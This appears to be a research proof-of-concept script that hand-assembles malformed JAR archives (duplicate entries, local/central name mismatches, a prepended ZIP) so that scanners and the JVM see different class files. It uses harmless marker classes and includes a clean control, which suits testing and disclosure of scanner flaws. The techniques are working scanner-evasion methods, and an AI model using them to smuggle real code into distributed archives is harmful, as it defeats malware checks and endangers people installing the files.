#!/usr/bin/env python3
"""
craft.py — build proof-of-concept JARs that make parsers disagree.

Everything is STORED (no compression) so the bytes are plainly visible, and every
payload is one of the two harmless Marker.class variants. We assemble the raw ZIP
structures by hand because real zip libraries refuse to create the malformations
that are the whole point here.

A ZIP is: [ local file records... ][ central directory records... ][ EOCD ]
The JVM (java.util.zip) trusts the CENTRAL DIRECTORY and uses it to find data by the
offset it records. Many scanners instead read the stream of LOCAL records front-to-back.
When those two views disagree, the scanner and the JVM see different mods.
"""
import binascii, os, struct, sys

def crc32(b): return binascii.crc32(b) & 0xffffffff

def local_record(name: bytes, data: bytes, method=0, crc=None, csize=None, usize=None):
    """One local file header + its data. Fields default to match `data` but can be forced."""
    crc = crc32(data) if crc is None else crc
    csize = len(data) if csize is None else csize
    usize = len(data) if usize is None else usize
    hdr = struct.pack("<IHHHHHIIIHH",
        0x04034b50, 20, 0, method, 0, 0, crc, csize, usize, len(name), 0)
    return hdr + name + data

def central_record(name: bytes, data_for_meta: bytes, local_offset: int,
                   method=0, crc=None, csize=None, usize=None):
    crc = crc32(data_for_meta) if crc is None else crc
    csize = len(data_for_meta) if csize is None else csize
    usize = len(data_for_meta) if usize is None else usize
    return struct.pack("<IHHHHHHIIIHHHHHII",
        0x02014b50, 20, 20, 0, method, 0, 0, crc, csize, usize,
        len(name), 0, 0, 0, 0, 0, local_offset) + name

def eocd(n_entries: int, cd_size: int, cd_offset: int):
    return struct.pack("<IHHHHIIH",
        0x06054b50, 0, 0, n_entries, n_entries, cd_size, cd_offset, 0)

def assemble(local_blobs, central_specs, prepend=b""):
    """
    local_blobs : list of raw local-record bytes, concatenated in order.
    central_specs: list of dicts -> central_record(**spec), but each spec gives
                   'local_index' (which local record it points at) instead of an offset,
                   so we can point central entries at any local record we like.
    """
    offsets, pos = [], len(prepend)
    body = bytearray(prepend)
    for blob in local_blobs:
        offsets.append(pos)
        body += blob
        pos += len(blob)
    cd_offset = len(body)
    cd = bytearray()
    for spec in central_specs:
        li = spec.pop("local_index")
        cd += central_record(local_offset=offsets[li], **spec)
    body += cd
    body += eocd(len(central_specs), len(cd), cd_offset)
    return bytes(body)

def main():
    here = os.path.dirname(os.path.abspath(__file__))
    benign   = open(os.path.join(here, "build/benign/Marker.class"), "rb").read()
    smuggled = open(os.path.join(here, "build/smuggled/Marker.class"), "rb").read()
    out = os.path.join(here, "poc"); os.makedirs(out, exist_ok=True)
    N = b"Marker.class"

    # --- PoC 1: duplicate entry ----------------------------------------------------
    # Two local records both named Marker.class: BENIGN first, SMUGGLED second.
    # Two central records, one per copy. Scanners that stop at the first match see
    # BENIGN; a JVM that takes the last duplicate loads SMUGGLED.
    L = [local_record(N, benign), local_record(N, smuggled)]
    C = [dict(name=N, data_for_meta=benign, local_index=0),
         dict(name=N, data_for_meta=smuggled, local_index=1)]
    open(os.path.join(out, "dup_entry.jar"), "wb").write(assemble(L, C))

    # --- PoC 2: local/central name mismatch ---------------------------------------
    # One local record whose LOCAL name is 'Readme.txt' but whose data is the SMUGGLED
    # Marker class. The central directory lists that same data under 'Marker.class'.
    # A scanner enumerating local headers sees only a text file; the JVM asks the
    # central directory for Marker.class and loads the smuggled class.
    L = [local_record(b"Readme.txt", smuggled)]
    C = [dict(name=N, data_for_meta=smuggled, local_index=0)]
    open(os.path.join(out, "name_mismatch.jar"), "wb").write(assemble(L, C))

    # --- PoC 3: prepended ZIP (Janus family) --------------------------------------
    # A complete benign JAR, then a second complete JAR concatenated after it. The
    # trailing EOCD (the one most readers honor) points at the SMUGGLED central dir.
    # Tools that scan local records from the front may extract the benign copy first.
    first = assemble([local_record(N, benign)],
                     [dict(name=N, data_for_meta=benign, local_index=0)])
    L = [local_record(N, smuggled)]
    C = [dict(name=N, data_for_meta=smuggled, local_index=0)]
    open(os.path.join(out, "prepend.jar"), "wb").write(assemble(L, C, prepend=first))

    # --- control: a normal, clean JAR ---------------------------------------------
    L = [local_record(N, benign)]
    C = [dict(name=N, data_for_meta=benign, local_index=0)]
    open(os.path.join(out, "clean.jar"), "wb").write(assemble(L, C))

    for f in sorted(os.listdir(out)):
        print(f"{f:20} {os.path.getsize(os.path.join(out, f))} bytes")

if __name__ == "__main__":
    main()
